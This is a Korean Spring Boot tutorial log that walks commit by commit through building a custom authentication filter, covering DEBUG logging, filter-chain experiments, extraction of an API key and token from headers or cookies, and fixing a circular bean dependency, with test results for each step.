| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/resources/application.yaml` | `logging.level`에 `com.back: DEBUG` 추가 |

`com.back` 패키지 아래 모든 클래스의 DEBUG 로그가 출력됩니다. 이제 요청마다 099에서 바꾼 `"Processing request for ..."` 로그가 보여서, 우리 필터가 실제로 실행되는 것을 확인할 수 있습니다.

#### 코드 상세 설명

> 줄 번호는 100 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `application.yaml`**

```yaml
23  logging:
24    level:
25      com.back: DEBUG
26      org.hibernate.orm.jdbc.bind: TRACE
27      org.hibernate.orm.jdbc.extract: TRACE
28      org.springframework.transaction.interceptor: TRACE
```

- **[24~25]** `logging.level.<패키지 또는 클래스 이름>: <레벨>` 형식으로, 그 패키지(와 하위 패키지)의 로그를 어느 레벨부터 출력할지 정합니다. `com.back: DEBUG`이므로 우리 코드 전체(`com.back...`)는 DEBUG 이상이 출력됩니다. `CustomAuthenticationFilter`는 `com.back.global.security` 패키지에 있으므로 여기에 포함됩니다.
- **[26~28]** 원래 있던 설정입니다. SQL 바인딩 값, 트랜잭션 동작을 보려고 특정 패키지를 TRACE로 둔 것과 같은 방식입니다.
- `application.yaml`에 두었으므로 개발(`dev`)·테스트(`test`) 프로필 모두에 적용됩니다.

**테스트 결과**: `./gradlew test` 전체 통과 (37개)

## 106강: 로그 레벨, 개발·테스트 환경에서는 DEBUG로 (커밋 없음)

105강에서 만든 `CustomAuthenticationFilter`는 `logger.debug(...)`로 요청 URI를 찍습니다. 그런데 스프링 부트의 기본 로그 레벨은 `INFO`라서, 아무 설정이 없으면 `debug`로 찍은 로그는 화면에 나오지 않습니다. 105강 마지막 커밋에서 `application.yaml`의 `logging.level`에 `com.back: DEBUG`를 넣어 둔 것이 이 때문입니다. 이 설정은 "`com.back` 패키지 아래 클래스들은 `DEBUG` 이상 로그를 출력하라"는 뜻입니다.

**로그 레벨 표**

| 레벨명 | 숫자 | 설명 |
|---|---|---|
| TRACE | 0 | 가장 상세한 로그, 디버깅용 |
| DEBUG | 1 | 개발/디버깅용, 상세 정보 |
| INFO | 2 | 디폴트, 일반적인 정보, 서비스 상태 |
| WARN | 3 | 경고, 문제 가능성 있음 |
| ERROR | 4 | 에러, 예외 발생 |
| FATAL | 5 | 치명적 에러, 시스템 중단 가능 |

- 숫자가 낮을수록 더 상세하고 사소한 로그입니다. 레벨을 정하면 **그 레벨 이상**만 출력됩니다. 예를 들어 `INFO`로 두면 `TRACE`, `DEBUG`는 나오지 않고 `INFO`, `WARN`, `ERROR`만 나옵니다.
- 보통 운영 환경에서는 `INFO` 이상만 출력합니다.
- 개발·테스트 환경에서는 `DEBUG`로 낮춰 두는 것이 좋습니다. 그래야 필터 안에서 찍는 `logger.debug` 같은 로그로 요청이 어떻게 처리되는지 따라갈 수 있습니다. 107강 이후 필터 실험에서도 이 로그를 보며 진행합니다.

## 107강: `CustomAuthenticationFilter`에서 여러 가지 실험

105강에서 `UsernamePasswordAuthenticationFilter` 앞에 끼워 넣은 `CustomAuthenticationFilter`는 아직 로그만 찍고 그대로 통과시킵니다. 앞으로 이 필터에서 인증을 처리할 텐데, 그 전에 필터가 요청을 **막을 수도 있고**, **다음으로 넘기지 않으면 요청이 멈춘다**는 것을 직접 확인해 봅니다.

필터의 핵심은 `filterChain.doFilter(request, response)` 한 줄입니다. 이 줄을 부르면 요청이 다음 필터로, 결국 컨트롤러까지 갑니다. 부르지 않으면 요청은 필터에서 끝나고, 그때까지 `response`에 써 둔 내용이 그대로 응답이 됩니다.

커밋은 세 개로 나뉩니다. 101은 `/api/`로 시작하는 요청을 모두 404로 막는 실험, 102는 `doFilter` 호출을 없애는 실험, 103은 105강 상태로 되돌리기입니다.

### 커밋 101: 실험 1, 필터에서 `/api/` 요청을 모두 404로 막기 (107강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/global/security/CustomAuthenticationFilter.java` | URI가 `/api/`로 시작하면 다음 필터로 넘기지 않고 404 JSON 응답을 직접 써서 끝냄 |

필터가 컨트롤러보다 먼저 요청을 받아 **막을 수 있다**는 것을 확인하는 실험 커밋입니다. 이 커밋에서는 모든 API 요청이 컨트롤러에 닿지 못하고 같은 404 응답을 받으므로, 기존 API 테스트들이 기대하는 응답과 다릅니다. 103에서 되돌립니다.

#### 코드 상세 설명

> 줄 번호는 101 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `CustomAuthenticationFilter.java`**

```java
17      protected void doFilterInternal(HttpServletRequest request, HttpServletResponse response, FilterChain filterChain) throws ServletException, IOException {
18          logger.debug("Processing request for " + request.getRequestURI());
19
20          if (request.getRequestURI().startsWith("/api/")) {
21              response.setStatus(HttpServletResponse.SC_NOT_FOUND);
22              response.setContentType("application/json;charset=UTF-8");
23              response.getWriter().write("{\"resultCode\": \"404-1\", \"msg\": \"메롱\"}");
24              return;
25          }
26
27          filterChain.doFilter(request, response);
28      }
```

- **[18]** 106강에서 본 `DEBUG` 로그입니다. `com.back: DEBUG` 설정 덕분에 요청마다 URI가 출력됩니다.
- **[20]** `getRequestURI()`는 요청 경로(예: `/api/v1/posts`)를 돌려줍니다. `/api/`로 시작하는 요청만 골라 막습니다. h2-console이나 favicon 같은 요청은 [27]로 가서 평소대로 처리됩니다.
- **[21]** 응답 상태 코드를 404로 정합니다. `HttpServletResponse.SC_NOT_FOUND`는 숫자 `404`를 담은 상수입니다.
- **[22]** 응답 본문이 JSON이고 UTF-8로 인코딩된다고 알립니다. 한글 `메롱`이 깨지지 않게 `charset=UTF-8`을 함께 적었습니다.
- **[23]** `response.getWriter()`로 응답 본문에 글자를 직접 씁니다. 컨트롤러가 `RsData`를 돌려줄 때 스프링이 JSON으로 바꿔 주던 일을 여기서는 손으로 하는 셈입니다. 자바 문자열 안의 `\"`는 큰따옴표 문자 자체입니다. 실제로 나가는 본문은 `{"resultCode": "404-1", "msg": "메롱"}`입니다.
- **[24]** `return`으로 메서드를 끝내므로 [27]의 `filterChain.doFilter`가 불리지 않습니다. 요청은 다음 필터로도, 컨트롤러로도 가지 않고 여기서 끝나며, [21~23]에서 써 둔 내용이 그대로 응답이 됩니다.

| 경우 | 요청 | 응답 |
|---|---|---|
| API 요청 | `GET /api/v1/posts` 등 `/api/`로 시작하는 모든 요청 | `404`, `{"resultCode": "404-1", "msg": "메롱"}` |
| API가 아닌 요청 | `/h2-console` 등 | 평소와 같음 |

**테스트 결과**: `./gradlew test` 37개 중 33개 실패

- 실패: `ApiV1MemberControllerTest > 회원가입`
- 실패: `ApiV1MemberControllerTest > 로그인`
- 실패: `ApiV1MemberControllerTest > 내 정보`
- 실패: `ApiV1MemberControllerTest > 내 정보, with apiKey Cookie`
- 실패: `ApiV1MemberControllerTest > 로그아웃`
- 실패: `ApiV1MemberControllerTest > 엑세스 토큰이 만료되었거나 유효하지 않다면 apiKey를 통해서 재발급`
- 실패: `ApiV1PostControllerTest > 글 작성`
- 실패: `ApiV1PostControllerTest > 글 수정`
- 실패: `ApiV1PostControllerTest > 글 삭제`
- 실패: `ApiV1PostControllerTest > 글 단건조회`
- 실패: `ApiV1PostControllerTest > 글 다건조회`
- 실패: `ApiV1PostControllerTest > 글 단건조회, 404`
- 실패: `ApiV1PostControllerTest > 글 작성, without title`
- 실패: `ApiV1PostControllerTest > 글 작성, without content`
- 실패: `ApiV1PostControllerTest > 글 작성, with wrong json syntax`
- 실패: `ApiV1PostControllerTest > 글 쓰기, without authorization header`
- 실패: `ApiV1PostControllerTest > 글 쓰기, with wrong authorization header`
- 실패: `ApiV1PostControllerTest > 글 수정, without permission`
- 실패: `ApiV1PostControllerTest > 글 삭제, without permission`
- 실패: `ApiV1PostControllerTest > 글 쓰기, with wrong apiKey, with valid accessToken`
- 실패: `ApiV1PostControllerTest > 글 쓰기, with wrong apiKey cookie, with valid accessToken cookie`
- 실패: `ApiV1AdmPostControllerTest > count`
- 실패: `ApiV1PostCommentControllerTest > 댓글 단건조회`
- 실패: `ApiV1PostCommentControllerTest > 댓글 다건조회`
- 실패: `ApiV1PostCommentControllerTest > 댓글 삭제`
- 실패: `ApiV1PostCommentControllerTest > 댓글 수정`
- 실패: `ApiV1PostCommentControllerTest > 댓글 작성`
- 실패: `ApiV1PostCommentControllerTest > 댓글 수정, without permission`
- 실패: `ApiV1PostCommentControllerTest > 댓글 삭제, without permission`
- 실패: `ApiV1AdmMemberControllerTest > 다건조회`
- 실패: `ApiV1AdmMemberControllerTest > 단건조회`
- 실패: `ApiV1AdmMemberControllerTest > 다건조회, without permission`
- 실패: `ApiV1AdmMemberControllerTest > 단건조회, without permission`

### 커밋 102: 실험 2, 필터에서 `filterChain.doFilter` 호출 제거 (107강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/global/security/CustomAuthenticationFilter.java` | 101의 404 분기와 `filterChain.doFilter(request, response)` 호출을 지워, 로그만 찍고 끝나는 필터로 만듦 |

필터가 **다음으로 넘기지 않으면** 어떻게 되는지 확인하는 실험 커밋입니다. 이제 이 필터를 거치는 모든 요청이 필터에서 멈춥니다. 강의 노트에는 "주석 처리"라고 되어 있지만, 원본 커밋에서는 해당 줄들을 지웠습니다(강의 원본 그대로).

#### 코드 상세 설명

> 줄 번호는 102 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `CustomAuthenticationFilter.java`**

```java
15  public class CustomAuthenticationFilter extends OncePerRequestFilter {
16      @Override
17      protected void doFilterInternal(HttpServletRequest request, HttpServletResponse response, FilterChain filterChain) throws ServletException, IOException {
18          logger.debug("Processing request for " + request.getRequestURI());
19      }
20  }
```

- **[17~19]** 로그 한 줄만 찍고 메서드가 끝납니다. `filterChain.doFilter(request, response)`가 없으므로 요청은 다음 필터로 넘어가지 않습니다. 105강에서 이 필터를 `addFilterBefore`로 시큐리티 필터 체인에 넣었으므로, 이 필터를 지나는 요청은 컨트롤러는 물론 h2-console까지 아무 데도 닿지 못합니다.
- 101과 달리 `response`에 아무것도 쓰지 않았습니다. 그래서 응답은 상태 코드도 본문도 따로 정하지 않은 빈 응답이 됩니다.
- 정리하면 필터에서 요청을 계속 진행시키려면 **반드시** `filterChain.doFilter`를 불러야 합니다. 108강부터 필터에 분기를 넣을 때 각 분기마다 `doFilter`를 부르고 `return`하는 이유가 여기 있습니다.

**테스트 결과**: `./gradlew test` 37개 중 33개 실패

- 실패: `ApiV1MemberControllerTest > 회원가입`
- 실패: `ApiV1MemberControllerTest > 로그인`
- 실패: `ApiV1MemberControllerTest > 내 정보`
- 실패: `ApiV1MemberControllerTest > 내 정보, with apiKey Cookie`
- 실패: `ApiV1MemberControllerTest > 로그아웃`
- 실패: `ApiV1MemberControllerTest > 엑세스 토큰이 만료되었거나 유효하지 않다면 apiKey를 통해서 재발급`
- 실패: `ApiV1PostControllerTest > 글 작성`
- 실패: `ApiV1PostControllerTest > 글 수정`
- 실패: `ApiV1PostControllerTest > 글 삭제`
- 실패: `ApiV1PostControllerTest > 글 단건조회`
- 실패: `ApiV1PostControllerTest > 글 다건조회`
- 실패: `ApiV1PostControllerTest > 글 단건조회, 404`
- 실패: `ApiV1PostControllerTest > 글 작성, without title`
- 실패: `ApiV1PostControllerTest > 글 작성, without content`
- 실패: `ApiV1PostControllerTest > 글 작성, with wrong json syntax`
- 실패: `ApiV1PostControllerTest > 글 쓰기, without authorization header`
- 실패: `ApiV1PostControllerTest > 글 쓰기, with wrong authorization header`
- 실패: `ApiV1PostControllerTest > 글 수정, without permission`
- 실패: `ApiV1PostControllerTest > 글 삭제, without permission`
- 실패: `ApiV1PostControllerTest > 글 쓰기, with wrong apiKey, with valid accessToken`
- 실패: `ApiV1PostControllerTest > 글 쓰기, with wrong apiKey cookie, with valid accessToken cookie`
- 실패: `ApiV1AdmPostControllerTest > count`
- 실패: `ApiV1PostCommentControllerTest > 댓글 단건조회`
- 실패: `ApiV1PostCommentControllerTest > 댓글 다건조회`
- 실패: `ApiV1PostCommentControllerTest > 댓글 삭제`
- 실패: `ApiV1PostCommentControllerTest > 댓글 수정`
- 실패: `ApiV1PostCommentControllerTest > 댓글 작성`
- 실패: `ApiV1PostCommentControllerTest > 댓글 수정, without permission`
- 실패: `ApiV1PostCommentControllerTest > 댓글 삭제, without permission`
- 실패: `ApiV1AdmMemberControllerTest > 다건조회`
- 실패: `ApiV1AdmMemberControllerTest > 단건조회`
- 실패: `ApiV1AdmMemberControllerTest > 다건조회, without permission`
- 실패: `ApiV1AdmMemberControllerTest > 단건조회, without permission`

### 커밋 103: 필터를 원래대로 되돌림 (107강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/global/security/CustomAuthenticationFilter.java` | `filterChain.doFilter(request, response)` 호출을 다시 넣어 105강 마지막 상태로 복구 |

두 실험을 마치고 필터를 로그만 찍고 통과시키는 원래 모습으로 되돌립니다. 이 커밋의 필터 코드는 105강 마지막 커밋과 똑같습니다.

#### 코드 상세 설명

> 줄 번호는 103 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `CustomAuthenticationFilter.java`**

```java
17      protected void doFilterInternal(HttpServletRequest request, HttpServletResponse response, FilterChain filterChain) throws ServletException, IOException {
18          logger.debug("Processing request for " + request.getRequestURI());
19
20          filterChain.doFilter(request, response);
21      }
```

- **[20]** 다음 필터로 요청을 넘깁니다. 이 줄이 있어야 요청이 시큐리티의 나머지 필터를 거쳐 컨트롤러까지 갑니다(102 참고).

**테스트 결과**: `./gradlew test` 전체 통과 (37개)

## 108강: 인증·인가가 필요 없는 요청은 패스, apiKey·accessToken 얻기

107강 실험으로 필터가 요청을 통과시키거나 막을 수 있다는 것을 확인했습니다. 이제 `CustomAuthenticationFilter`에서 실제 인증을 시작합니다. 첫 단계는 두 가지입니다.

1. **검사할 필요가 없는 요청은 그냥 통과시킵니다.** `/api/`로 시작하지 않는 요청(h2-console, favicon 등)과, 로그인·로그아웃·회원가입처럼 로그인 전에 쓰는 API가 여기에 해당합니다.
2. 나머지 API 요청에서는 75강의 `Rq.getActor`와 같은 방식으로 **헤더(`Bearer {apiKey} {accessToken}`) 또는 쿠키에서 apiKey와 엑세스 토큰을 꺼냅니다.** 이번 강에서는 꺼낸 값을 로그로 찍기만 합니다.

값을 꺼내려고 필터가 `Rq`를 주입받자, 스프링 빈 사이에 순환참조가 생겨 앱이 시작되지 않습니다(자세한 해설은 109강). 그래서 커밋이 둘로 나뉩니다. 104는 강의 흐름대로 필터에 `Rq`를 쓰는 코드를 넣은 커밋이고, 105는 `PasswordEncoder` 빈을 `SecurityConfig`에서 `AppConfig`로 옮겨 순환참조를 끊는 커밋입니다.

### 커밋 104: 필터에서 인증 불필요 요청은 패스, apiKey·accessToken 추출 (108강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/global/security/CustomAuthenticationFilter.java` | `Rq` 주입. API가 아닌 요청과 로그인·로그아웃·회원가입 요청은 바로 통과시키고, 나머지는 헤더 또는 쿠키에서 apiKey와 엑세스 토큰을 꺼내 로그로 찍음 |
| `src/main/java/com/back/global/rq/Rq.java` | 필터에서 쓸 수 있도록 `getHeader`, `getCookieValue`를 `private`에서 `public`으로 변경 |

필터가 요청에서 인증정보를 꺼내는 데까지 진행합니다. 꺼낸 값으로 아직 아무것도 하지 않고 로그만 찍습니다. 이 커밋에서는 `CustomAuthenticationFilter → Rq → MemberService → SecurityConfig → CustomAuthenticationFilter`의 순환참조 때문에 앱(테스트의 스프링 컨텍스트 포함)이 시작되지 않습니다. 105에서 고치고, 109강에서 오류를 해설합니다.

#### 코드 상세 설명

> 줄 번호는 104 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `Rq.java`**

```java
79      public String getHeader(String name, String defaultValue) {
...
96      public String getCookieValue(String name, String defaultValue) {
```

- **[79], [96]** 52강에서 만든 두 도우미 메서드입니다. 지금까지는 `Rq` 안의 `getActor`만 썼기 때문에 `private`이었습니다. 이제 다른 클래스(`CustomAuthenticationFilter`)에서 불러야 하므로 `public`으로 엽니다. 메서드 내용은 그대로입니다.

**② `CustomAuthenticationFilter.java`**

```java
16  @Component
17  @RequiredArgsConstructor
18  public class CustomAuthenticationFilter extends OncePerRequestFilter {
19      private final Rq rq;
20
21      @Override
22      protected void doFilterInternal(HttpServletRequest request, HttpServletResponse response, FilterChain filterChain) throws ServletException, IOException {
23          logger.debug("Processing request for " + request.getRequestURI());
24
25          // API 요청이 아니라면 패스
26          if (!request.getRequestURI().startsWith("/api/")) {
27              filterChain.doFilter(request, response);
28              return;
29          }
30
31          // 인증, 인가가 필요없는 API 요청이라면 패스
32          if (List.of("/api/v1/members/login", "/api/v1/members/logout", "/api/v1/members/join").contains(request.getRequestURI())) {
33              filterChain.doFilter(request, response);
34              return;
35          }
36
37          String apiKey;
38          String accessToken;
39
40          String headerAuthorization = rq.getHeader("Authorization", "");
41
42          if (!headerAuthorization.isBlank()) {
43              if (!headerAuthorization.startsWith("Bearer "))
44                  throw new ServiceException("401-2", "Authorization 헤더가 Bearer 형식이 아닙니다.");
45
46              String[] headerAuthorizationBits = headerAuthorization.split(" ", 3);
47
48              apiKey = headerAuthorizationBits[1];
49              accessToken = headerAuthorizationBits.length == 3 ? headerAuthorizationBits[2] : "";
50          } else {
51              apiKey = rq.getCookieValue("apiKey", "");
52              accessToken = rq.getCookieValue("accessToken", "");
53          }
54
55          logger.debug("apiKey : " + apiKey);
56          logger.debug("accessToken : " + accessToken);
57
58          filterChain.doFilter(request, response);
59      }
60  }
```

- **[16~19]** 필터는 `@Component`로 등록된 스프링 빈이므로 다른 빈을 주입받을 수 있습니다. `@RequiredArgsConstructor`가 `final` 필드 `rq`를 받는 생성자를 만들어 주고, 스프링이 그 생성자로 `Rq` 빈을 넣어 줍니다. 헤더·쿠키 읽기 코드를 다시 쓰지 않고 `Rq`의 메서드를 그대로 쓰려는 것입니다.
- **[26~29]** URI가 `/api/`로 시작하지 않으면 인증할 대상이 아니므로 바로 다음 필터로 넘기고 `return`합니다. 107강 실험 2에서 본 것처럼 `doFilter`를 불러야 요청이 계속 진행되고, `return`이 있어야 아래 코드가 실행되지 않습니다. 이 "`doFilter` 후 `return`" 모양이 이 필터에서 계속 쓰는 패턴입니다.
- **[32~35]** 로그인·로그아웃·회원가입은 로그인하기 전에 쓰는 API이므로 인증정보를 볼 필요가 없습니다. `List.of(...)`로 만든 목록에 현재 URI가 들어 있는지 `contains`로 확인해, 들어 있으면 통과시킵니다.
- **[37~53]** 75강의 `Rq.getActor` 앞부분(헤더에서 `Bearer {apiKey} {accessToken}`을 쪼개거나, 헤더가 없으면 쿠키에서 꺼내기)과 같은 코드입니다. 차이는 `getHeader`, `getCookieValue` 앞에 `rq.`이 붙었다는 것뿐입니다.
  - **[43~44]** 헤더가 `Bearer `로 시작하지 않으면 `ServiceException`을 던집니다. 필터에서 던진 이 예외는 아직 따로 처리하지 않습니다(112강에서 처리).
- **[55~56]** 꺼낸 값을 `DEBUG` 로그로 확인합니다(106강).
- **[58]** 인증정보를 꺼낸 뒤에도 요청은 그대로 통과시킵니다. 이번 강은 "값 얻기"까지입니다.

| 경우 | 요청 | 필터의 동작 |
|---|---|---|
| API가 아닌 요청 | `GET /h2-console` 등 | 바로 통과 |
| 인증이 필요 없는 API | `POST /api/v1/members/login` 등 3개 | 바로 통과 |
| 그 밖의 API (헤더) | `Authorization: Bearer {apiKey} {accessToken}` | 두 값을 꺼내 로그 출력 후 통과 |
| 그 밖의 API (쿠키) | `Cookie: apiKey=...; accessToken=...` | 두 값을 꺼내 로그 출력 후 통과 |
| 헤더 형식이 틀림 | `Authorization: xxx` | `ServiceException("401-2", ...)` 발생 |

**테스트 결과**: `./gradlew test` 37개 중 37개 실패

- 실패: `ApiV1MemberControllerTest > 회원가입`
- 실패: `ApiV1MemberControllerTest > 로그인`
- 실패: `ApiV1MemberControllerTest > 내 정보`
- 실패: `ApiV1MemberControllerTest > 내 정보, with apiKey Cookie`
- 실패: `ApiV1MemberControllerTest > 로그아웃`
- 실패: `ApiV1MemberControllerTest > 엑세스 토큰이 만료되었거나 유효하지 않다면 apiKey를 통해서 재발급`
- 실패: `ApiV1PostControllerTest > 글 작성`
- 실패: `ApiV1PostControllerTest > 글 수정`
- 실패: `ApiV1PostControllerTest > 글 삭제`
- 실패: `ApiV1PostControllerTest > 글 단건조회`
- 실패: `ApiV1PostControllerTest > 글 다건조회`
- 실패: `ApiV1PostControllerTest > 글 단건조회, 404`
- 실패: `ApiV1PostControllerTest > 글 작성, without title`
- 실패: `ApiV1PostControllerTest > 글 작성, without content`
- 실패: `ApiV1PostControllerTest > 글 작성, with wrong json syntax`
- 실패: `ApiV1PostControllerTest > 글 쓰기, without authorization header`
- 실패: `ApiV1PostControllerTest > 글 쓰기, with wrong authorization header`
- 실패: `ApiV1PostControllerTest > 글 수정, without permission`
- 실패: `ApiV1PostControllerTest > 글 삭제, without permission`
- 실패: `ApiV1PostControllerTest > 글 쓰기, with wrong apiKey, with valid accessToken`
- 실패: `ApiV1PostControllerTest > 글 쓰기, with wrong apiKey cookie, with valid accessToken cookie`
- 실패: `AuthTokenServiceTest > authTokenService 서비스가 존재한다.`
- 실패: `AuthTokenServiceTest > jjwt 최신 방식으로 JWT 생성, {name="Paul", age=23}, 그리고 payload 추출`
- 실패: `AuthTokenServiceTest > Ut.jwt.toString 를 통해서 JWT 생성, {name="Paul", age=23}, 그리고 jwt 유효성 체크, 그리고 payload 추출`
- 실패: `AuthTokenServiceTest > authTokenService.genAccessToken(member); authTokenService.payload(accessToken);`
- 실패: `ApiV1AdmPostControllerTest > count`
- 실패: `ApiV1PostCommentControllerTest > 댓글 단건조회`
- 실패: `ApiV1PostCommentControllerTest > 댓글 다건조회`
- 실패: `ApiV1PostCommentControllerTest > 댓글 삭제`
- 실패: `ApiV1PostCommentControllerTest > 댓글 수정`
- 실패: `ApiV1PostCommentControllerTest > 댓글 작성`
- 실패: `ApiV1PostCommentControllerTest > 댓글 수정, without permission`
- 실패: `ApiV1PostCommentControllerTest > 댓글 삭제, without permission`
- 실패: `ApiV1AdmMemberControllerTest > 다건조회`
- 실패: `ApiV1AdmMemberControllerTest > 단건조회`
- 실패: `ApiV1AdmMemberControllerTest > 다건조회, without permission`
- 실패: `ApiV1AdmMemberControllerTest > 단건조회, without permission`

### 커밋 105: `PasswordEncoder` 빈을 `AppConfig`로 옮겨 순환참조 해결 (108강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/global/security/SecurityConfig.java` | `passwordEncoder()` 빈 메서드와 관련 import 제거 |
| `src/main/java/com/back/global/app/AppConfig.java` | `passwordEncoder()` 빈 메서드 추가 (`BCryptPasswordEncoder`) |

104에서 생긴 순환참조를 끊어 앱이 다시 시작되게 합니다. `PasswordEncoder` 빈의 내용(`BCryptPasswordEncoder`)은 그대로이고, 그 빈을 만드는 **위치**만 바뀝니다.

#### 코드 상세 설명

> 줄 번호는 105 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `SecurityConfig.java`**

```java
12  @Configuration
13  @RequiredArgsConstructor
14  public class SecurityConfig {
15      private final CustomAuthenticationFilter customAuthenticationFilter;
16
17      @Bean
18      public SecurityFilterChain filterChain(HttpSecurity http) {
```

- **[15]** `SecurityConfig`는 여전히 생성자로 `CustomAuthenticationFilter`를 받습니다(105강).
- 104강에서 넣었던 `passwordEncoder()` 빈 메서드가 [15]와 [17] 사이에서 빠졌습니다. `@Bean` 메서드는 그 메서드가 들어 있는 설정 클래스 빈이 있어야 호출될 수 있습니다. 그래서 `PasswordEncoder`가 여기 있는 동안에는 `PasswordEncoder`를 쓰는 `MemberService`가 `SecurityConfig`에 의존하게 되고, 그것이 109강에서 본 고리의 한 마디(`memberService → securityConfig`)였습니다.

**② `AppConfig.java`**

```java
 7  import org.springframework.security.crypto.bcrypt.BCryptPasswordEncoder;
 8  import org.springframework.security.crypto.password.PasswordEncoder;
...
35      @Bean
36      public PasswordEncoder passwordEncoder() {
37          return new BCryptPasswordEncoder();
38      }
```

- **[35~38]** `SecurityConfig`에 있던 메서드를 그대로 옮겼습니다. `AppConfig`도 `@Configuration` 클래스이므로 `@Bean` 메서드가 돌려주는 객체가 스프링 빈으로 등록됩니다. `MemberService`는 타입(`PasswordEncoder`)으로 빈을 주입받으므로 코드 수정 없이 이 빈을 받습니다.
- `AppConfig`는 `CustomAuthenticationFilter`에 의존하지 않습니다. 이제 의존 관계는 `customAuthenticationFilter → rq → memberService → appConfig`로 끝나고, 다시 필터로 돌아오는 고리가 없습니다.

**테스트 결과**: `./gradlew test` 전체 통과 (37개)

## 109강: 순환참조 오류 해설 (커밋 없음)

108강 첫 커밋(104)에서 앱을 실행하면 다음 오류가 나며 시작되지 않습니다.

```
***************************
APPLICATION FAILED TO START
***************************

Description:

The dependencies of some of the beans in the application context form a cycle:

┌─────┐
|  customAuthenticationFilter defined in file [...\CustomAuthenticationFilter.class]
↑     ↓
|  rq defined in file [...\Rq.class]
↑     ↓
|  memberService defined in file [...\MemberService.class]
↑     ↓
|  securityConfig defined in file [...\SecurityConfig.class]
└─────┘


Action:

Relying upon circular references is discouraged and they are prohibited by default. Update your application to remove the dependency cycle between beans. As a last resort, it may be possible to break the cycle automatically by setting spring.main.allow-circular-references to true.
```

**오류 내용 풀이**

1. `customAuthenticationFilter` 빈을 만들려고 합니다.
2. `customAuthenticationFilter`는 `rq` 빈이 필요해서(108강에서 추가한 `private final Rq rq`) `rq` 빈을 만들려고 합니다.
3. `rq`를 만들려면 `memberService` 빈이 필요합니다(`Rq`의 `private final MemberService memberService`).
4. `memberService`를 만들려면 `PasswordEncoder` 빈이 필요한데(104강), 그 빈은 `securityConfig` 안의 `@Bean` 메서드가 만듭니다. 그래서 `securityConfig` 빈을 먼저 만들려고 합니다.
5. 그런데 `securityConfig`는 생성자로 `customAuthenticationFilter`를 받으므로(105강) 다시 1번이 필요해집니다.

즉 `customAuthenticationFilter → rq → memberService → securityConfig → customAuthenticationFilter` 순으로 꼬리에 꼬리를 물어, 스프링이 "순환참조가 감지되어 빈을 생성할 수 없다"는 오류를 냅니다.

- 모든 의존성을 `@RequiredArgsConstructor`가 만든 **생성자**로 받고 있으므로, 상대 빈이 완성되어야 내 빈을 만들 수 있습니다. 서로가 서로를 먼저 요구하니 어느 쪽도 먼저 만들 수 없습니다.
- 오류 메시지의 `Action`은 의존 관계를 고치라고 권합니다. `spring.main.allow-circular-references`를 `true`로 두는 방법은 "최후의 수단"이라고 적혀 있습니다.
- 108강 두 번째 커밋(105)은 고리 중 한 곳인 `memberService → securityConfig`를 끊습니다. `PasswordEncoder` 빈을 `SecurityConfig`가 아닌 `AppConfig`에서 만들면 `memberService`는 더 이상 `securityConfig`를 필요로 하지 않습니다.

## 110강: `CustomAuthenticationFilter`는 로그인 안 한 요청도 허용해야 한다

`CustomAuthenticationFilter`는 들어오는 **모든 요청**을 한 번씩 검사합니다. 그런데 어떤 요청은 로그인하지 않은 사람도 쓸 수 있어야 합니다. 예를 들어 회원가입, 로그인, 공지사항 보기 같은 기능입니다. 필터가 "로그인한 사람만 통과"시키면 로그인 안 한 사람은 아무것도 할 수 없게 됩니다.

그래서 이 필터는 **"이 사람이 로그인했는지"만 확인하고, 로그인하지 않았어도 막지 않고 다음 단계로 넘깁니다.** "이 요청은 로그인이 필요하다"는 판단은 스프링 시큐리티의 다른 설정(`@PreAuthorize`, 설정 파일 등)이 맡습니다. 강의 노트의 비유로는 "필터는 모든 사람의 신분증을 확인만 하고, 입장 여부는 다른 경비원이 결정한다"입니다.

이번 강에서는 apiKey와 엑세스 토큰이 **둘 다 없으면** 바로 통과시키는 분기를 넣습니다.

### 커밋 106: apiKey와 accessToken이 둘 다 없으면 필터 통과 (110강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/global/security/CustomAuthenticationFilter.java` | apiKey·엑세스 토큰이 있는지 나타내는 변수 두 개를 만들고, 둘 다 없으면 바로 다음 필터로 넘기는 분기 추가 |

로그인하지 않은 요청(인증정보가 하나도 없는 요청)을 필터가 막지 않고 통과시키도록 분명히 해 둡니다. 분기 뒤에도 아직 `doFilter`만 있으므로 지금은 동작이 이전과 같고, 111강에서 이 분기 아래에 인증 코드를 채웁니다.

#### 코드 상세 설명

> 줄 번호는 106 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `CustomAuthenticationFilter.java`**

```java
55          logger.debug("apiKey : " + apiKey);
56          logger.debug("accessToken : " + accessToken);
57
58          boolean isApiKeyExists = !apiKey.isBlank();
59          boolean isAccessTokenExists = !accessToken.isBlank();
60
61          if (!isApiKeyExists && !isAccessTokenExists) {
62              filterChain.doFilter(request, response);
63              return;
64          }
65
66          filterChain.doFilter(request, response);
67      }
```

- **[58~59]** 108강에서 헤더나 쿠키에서 꺼낸 값은, 없을 때 빈 문자열(`""`)입니다. `isBlank()`는 빈 문자열이나 공백뿐인 문자열이면 `true`이므로, 앞에 `!`를 붙이면 "값이 있다"가 됩니다. 조건을 이름 있는 `boolean` 변수로 빼 두면 아래 `if`문이 읽기 쉬워지고, 111강에서 같은 조건을 다시 쓸 때도 편합니다.
